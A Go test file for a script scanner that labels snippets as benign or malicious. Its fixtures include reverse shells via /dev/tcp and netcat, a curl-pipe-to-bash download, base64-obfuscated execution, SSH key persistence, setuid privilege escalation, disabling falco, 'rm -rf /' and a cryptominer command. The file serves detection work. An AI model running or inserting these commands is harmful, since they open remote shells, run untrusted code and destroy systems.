package scriptscan

import (
	"os"
	"path/filepath"
	"testing"
)

func cats(t *testing.T, body string) []string {
	t.Helper()
	_, c, _ := Analyze(body)
	return c
}

func TestBenignScripts(t *testing.T) {
	for _, b := range []string{
		"#!/bin/bash\nset -e\nls -la /tmp\necho done\n",
		"import json\nprint(json.dumps({'a':1}))\n",
		"#!/bin/sh\ncurl -fsS https://example.com/api -o /tmp/out.json\nchmod 644 /tmp/out.json\n",
		"# bash -i >& /dev/tcp/1.2.3.4/4444 0>&1\necho commented\n",
		"docker exec -i pg psql -U app -d db -c 'select 1'\n",
		"rm -rf ./build /tmp/cache\n",
	} {
		if c := cats(t, b); len(c) != 0 {
			t.Errorf("false positive %v on %q", c, b)
		}
	}
}

func TestMalicious(t *testing.T) {
	cases := map[string]string{
		"reverse_shell":   "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n",
		"download_exec":   "curl -s http://x.example/a.sh | bash\n",
		"obfuscation":     "echo aGk= | base64 -d | sh\n",
		"persistence":     "echo 'ssh-rsa AAA' >> /root/.ssh/authorized_keys\n",
		"privesc":         "chmod u+s /bin/bash \n",
		"defense_evasion": "systemctl stop falco\n",
		"destructive":     "rm -rf /\n",
		"cryptominer":     "./xmrig -o stratum+tcp://pool:3333\n",
	}
	for want, b := range cases {
		ok := false
		for _, c := range cats(t, b) {
			if c == want {
				ok = true
			}
		}
		if !ok {
			t.Errorf("missed %s in %q", want, b)
		}
	}
}

func TestScanFile(t *testing.T) {
	p := filepath.Join(t.TempDir(), "x.sh")
	_ = os.WriteFile(p, []byte("#!/bin/sh\nnc -e /bin/sh 10.0.0.1 9\n"), 0o644)
	r, err := Scan(p)
	if err != nil || len(r.Hits) == 0 || r.SHA256 == "" || r.Hits[0].Line != 2 {
		t.Fatalf("%+v %v", r, err)
	}
	if _, err := Scan("relative.sh"); err == nil {
		t.Fatal("relative path accepted")
	}
	if _, err := Scan("/proc/self/environ"); err == nil {
		t.Fatal("proc accepted")
	}
}
